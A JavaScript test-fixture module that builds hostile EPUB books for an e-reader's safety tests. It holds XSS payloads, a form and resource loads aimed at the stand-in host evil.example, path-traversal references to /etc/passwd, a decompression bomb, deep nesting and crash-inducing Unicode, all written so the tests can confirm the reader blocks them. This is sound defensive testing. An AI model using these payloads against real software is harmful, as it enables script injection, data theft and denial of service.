/**
 * Books made to attack the reader (safety epic, story S10), written into a
 * test's temp folder for hostile-books.e2e.mjs. Not a test file. Each one
 * tries a different way for a book to run code, reach the web, cover the
 * app's controls or exhaust the device. Every script here only sets
 * window.__pwned, which the tests check stays unset.
 */
import { writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { epubBytes } from './edge-books.mjs';

/** A sentence of ordinary text, so that each book has words to read. */
const TEXT = '<p>Marta vivía en una casa pequeña junto al río y miraba el agua cada mañana.</p>';

/** The strange words of strange.epub, each in a paragraph of its own between ordinary sentences. */
export const STRANGE_WORDS = {
  long: 'casa'.repeat(10_000),
  cut: 'pe\u200bque\u200bña',
  zeroWidth: '\u200b'.repeat(10_000),
  accents: `c${'\u0301\u0300\u0308\u0327\u0303'.repeat(100)}asa`,
  emoji: '👩‍👩‍👧‍👦'.repeat(2_000),
  direction: '\u202ecasa\u202c \u2067agua\u2069',
  digits: '1234567890'.repeat(5_000),
};

const STRANGE_TEXT = Object.values(STRANGE_WORDS).map((word) => `${TEXT}<p>río ${word} agua</p>`).join('\n') + TEXT;

/** An address no test answers: a request to it fails the test (lib/network.mjs). */
export const EVIL = 'https://evil.example';

/** Markup that would run a script if anything let it through. */
const SCRIPTS = [
  '<script>window.__pwned = "script"</script>',
  '<p><img src="missing.png" onerror="window.__pwned = \'onerror\'" alt="x"/></p>',
  '<p><a id="js-link" href="javascript:window.__pwned=\'link\'">un enlace raro</a></p>',
  '<svg xmlns="http://www.w3.org/2000/svg" onload="window.__pwned = \'svg onload\'"><script>window.__pwned = "svg script"</script></svg>',
  '<iframe srcdoc="&lt;script&gt;parent.__pwned = \'iframe\'&lt;/script&gt;"></iframe>',
  '<object data="data:text/html,&lt;script&gt;parent.__pwned=1&lt;/script&gt;"></object>',
  '<embed src="data:text/html,&lt;script&gt;parent.__pwned=1&lt;/script&gt;"/>',
  `<form action="${EVIL}/steal"><input name="q" value="x"/><button>enviar</button></form>`,
  '<p><span onclick="window.__pwned = \'click\'" onmouseover="window.__pwned = \'hover\'">palabra</span> con manos.</p>',
  // Markup that changes meaning once parsed twice ("mutation XSS").
  '<math><mtext><table><mglyph><style><img src=x onerror="window.__pwned=\'mxss\'"></style></mglyph></table></mtext></math>',
  `<meta http-equiv="refresh" content="0;url=${EVIL}/"/>`,
  `<base href="${EVIL}/"/>`,
].join('\n');

/** Markup and styles that would load something from the web. */
const OUTSIDE = [
  `<p><img src="${EVIL}/pixel.png" alt="pixel"/></p>`,
  `<video src="${EVIL}/v.mp4" poster="${EVIL}/poster.png"><source src="${EVIL}/s.mp4"/></video>`,
  `<audio src="${EVIL}/a.mp3" autoplay="autoplay"></audio>`,
  `<table background="${EVIL}/bg.png"><tr><td>celda</td></tr></table>`,
  `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image href="${EVIL}/i.png" width="10" height="10"/><use xlink:href="${EVIL}/u.svg#x"/></svg>`,
  `<p><a href="${EVIL}/page">un enlace afuera</a></p>`,
].join('\n');

const OUTSIDE_CSS = `@import url("${EVIL}/import.css");
@font-face { font-family: Evil; src: url("${EVIL}/font.woff2"); }
body { background: url("${EVIL}/bg.png"); }
p { background-image: image-set("${EVIL}/set.png" 1x); color: inherit; }`;

/** A box over the whole screen, above everything, that would hide the app's controls. */
const COVER_CSS = '.cover { position: fixed; inset: 0; z-index: 2147483647; background: rgba(255, 0, 0, 0.5); }';

/** Write the books into dir; returns their paths by name. */
export function writeHostileBooks(dir) {
  const files = {};
  const put = (name, bytes) => {
    files[name] = join(dir, name);
    writeFileSync(files[name], bytes);
  };
  put('scripts.epub', epubBytes({ title: 'Scripts', sections: [{ body: `${TEXT}\n${SCRIPTS}\n${TEXT}` }] }));
  put('outside.epub', epubBytes({
    title: 'Outside',
    sections: [{
      body: `${TEXT}\n${OUTSIDE}\n${TEXT}`,
      head: `<link rel="stylesheet" href="outside.css"/><link rel="stylesheet" href="${EVIL}/linked.css"/><style>${OUTSIDE_CSS}</style>`,
    }],
    extra: [['OEBPS/outside.css', OUTSIDE_CSS]],
  }));
  put('cover.epub', epubBytes({ title: 'Cover', sections: [{ head: `<style>${COVER_CSS}</style>`, body: `<div class="cover">${TEXT}</div>${TEXT}` }] }));
  // Names that try to climb out of the book, or are absolute.
  put('paths.epub', epubBytes({
    title: 'Paths',
    sections: [{ body: `${TEXT}<p><img src="../../../../etc/passwd" alt="a"/><img src="/etc/hosts" alt="b"/><a href="../../../index.html">arriba</a></p>` }],
    extra: [['../../escape.xhtml', '<p>fuera</p>'], ['/absolute.xhtml', '<p>absoluto</p>']],
  }));
  // 3,000 elements inside each other.
  put('deep.epub', epubBytes({ title: 'Deep', sections: [{ body: `${'<div>'.repeat(3000)}${TEXT}${'</div>'.repeat(3000)}` }] }));
  // A picture that unpacks from about 50 KB to 50 MB.
  put('bomb.epub', epubBytes({
    title: 'Bomb',
    sections: [{ body: `${TEXT}<p><img src="bomb.png" alt=""/></p>` }],
    extra: [['OEBPS/bomb.png', Buffer.alloc(50 * 2 ** 20), { deflate: true }]],
  }));
  // Text no book should hold but some do (red-team crash list, 21 Dec 2026): one "word" of 40,000 letters, a word cut by
  // zero-width spaces and a run of them, a letter under 500 accents, 2,000 emoji families, direction marks, and a number
  // of 50,000 digits.
  put('strange.epub', epubBytes({ title: 'Strange', sections: [{ body: STRANGE_TEXT }] }));
  return files;
}
